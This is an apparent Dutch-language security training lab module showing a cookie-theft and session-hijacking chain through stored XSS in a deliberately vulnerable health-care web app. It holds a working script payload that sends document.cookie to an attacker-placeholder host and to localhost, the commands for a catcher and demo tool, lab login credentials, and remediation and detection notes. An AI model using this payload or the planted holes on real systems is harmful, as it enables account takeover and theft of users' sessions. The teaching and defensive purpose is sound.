# Session capture — XSS → cookie theft → session hijacking

**Scenario-uitbreiding PHANTOM-MED** · HealthBridge-lab · Security Expert (PXL)

Deze module demonstreert hoe een aanvaller de **session token** van een
inloggende gebruiker buitmaakt en daarmee diens account overneemt.

> **Over de term "Man-in-the-Middle"** — een klassieke MitM zet zich op het
> *netwerk* tussen gebruiker en server (TLS-interceptie met bv. mitmproxy +
> een geïnstalleerd certificaat). Omdat dat een geprepareerde client vereist,
> demonstreren we hier de **applicatie-laag-variant** die hetzelfde doel bereikt
> en volledig reproduceerbaar is: een **stored XSS**-payload die de session-cookie
> onderschept zodra het slachtoffer de pagina laadt. Het eindresultaat is identiek
> aan een MitM die een sessiecookie afvangt: sessieovername zonder wachtwoord.
> (Aanvullend: de lab-app draait lokaal over **HTTP**, dus de cookie reist in
> plaintext — op een gedeeld netwerk is hij ook met Wireshark/mitmproxy af te
> luisteren. Dat is het echte MitM-verband.)

---

## De twee ingebouwde kwetsbaarheden die dit mogelijk maken

| # | Kwetsbaarheid | Locatie | OWASP / CWE |
|---|---------------|---------|-------------|
| 1 | **Stored XSS** — `/notes` slaat invoer onbewerkt op en rendert met `\| safe` | `app.py` (`/notes`) + `templates/notes.html` | A03 / CWE-79 |
| 2 | **Session-cookie zonder HttpOnly** — leesbaar via `document.cookie` | `app.py` (`SESSION_COOKIE_HTTPONLY = False`) | A05 / CWE-1004 |

Zonder (2) zou JavaScript de session-cookie niet kunnen lezen — HttpOnly is dus
precies de verdediging die hier ontbreekt.

---

## De aanvalsketen

```
1. Aanvaller plaatst op /notes een bericht met een verborgen <script>
      <script>new Image().src="http://AANVALLER:9000/steal?c="+encodeURIComponent(document.cookie)</script>
2. Slachtoffer logt in en opent /notes
3. De browser van het slachtoffer voert het script uit
      -> document.cookie (session token) wordt naar de aanvaller gestuurd
4. Aanvaller zet de buitgemaakte cookie in zijn eigen browser
      -> ingelogd als het slachtoffer, zonder wachtwoord
```

MITRE ATT&CK: **T1539** (Steal Web Session Cookie), **T1550.004** (Use Alternate
Authentication Material: Web Session Cookie), **T1059.007** (JavaScript).

---

## Geautomatiseerde demo (één commando)

```bash
cd red-team/tools
pip install -r requirements.txt
python mitm_demo.py --url http://localhost:8080
```

Dit start een in-process cookie-catcher, plant de payload, simuleert het
slachtoffer, vangt de cookie op en bewijst de overname. Voorbeeld:

```
[1] AANVALLER plant stored-XSS payload via /notes
[2] SLACHTOFFER 'dr.peeters' logt in en opent /notes
[3] [CATCHER] cookie ontvangen: session=eyJ1c2VyIjoiZHIucGVldGVycyJ9...
[4] /dashboard: HTTP 200 — ingelogd als: dr.peeters
    [+] Sessie overgenomen: aanvaller is nu 'dr.peeters' zonder wachtwoord.
```

---

## Live demo met een echte browser (voor de video)

1. **Start de catcher** (aanvallersserver):
   ```bash
   python cookie_catcher.py --port 9000
   ```
2. **Aanvaller plant de payload** — log in op de app, ga naar **Berichten**
   (`/notes`) en plaats dit bericht:
   ```html
   <script>new Image().src="http://localhost:9000/steal?c="+encodeURIComponent(document.cookie)</script>
   ```
3. **Slachtoffer** — log (in een ander/incognito-venster) in als bv.
   `dr.peeters` / `Peeters!456` en open **Berichten**.
4. In de terminal van de catcher verschijnt `[CAPTURED] session=...`.
5. **Aanvaller hergebruikt** de cookie: DevTools → Application → Cookies →
   waarde van `session` vervangen door de buitgemaakte waarde → refresh.
   Je bent nu ingelogd als het slachtoffer.

---

## Remediatie

| Kwetsbaarheid | Fix |
|---------------|-----|
| Session-cookie leesbaar door JS | `app.config['SESSION_COOKIE_HTTPONLY'] = True` (+ `SECURE` en `SAMESITE='Lax'`) |
| Stored XSS | Invoer escapen — verwijder `\| safe`; Jinja autoescaping aan laten |
| Cookie over HTTP | `SESSION_COOKIE_SECURE = True` + HTTPS afdwingen (App Service `httpsOnly`) |
| Verdediging in de diepte | Content-Security-Policy-header die inline scripts blokkeert |

---

## Detectie (blue team)

- **Netwerk/Sentinel:** uitgaande requests van cliënten naar een onbekend
  `/steal`-endpoint of een externe host met een `c=`-parameter die op een cookie lijkt.
- **App-logs:** `<script>`/`onerror=`/`document.cookie` in `/notes`-POSTs
  (sluit aan bij KQL-regel 09, uit te breiden met een XSS-patroon).
- **Preventie-signaal:** CSP-violations in `report-uri`.

> ⚠️ Alle bestanden in deze map zijn uitsluitend voor de eigen, geautoriseerde
> HealthBridge-labomgeving.
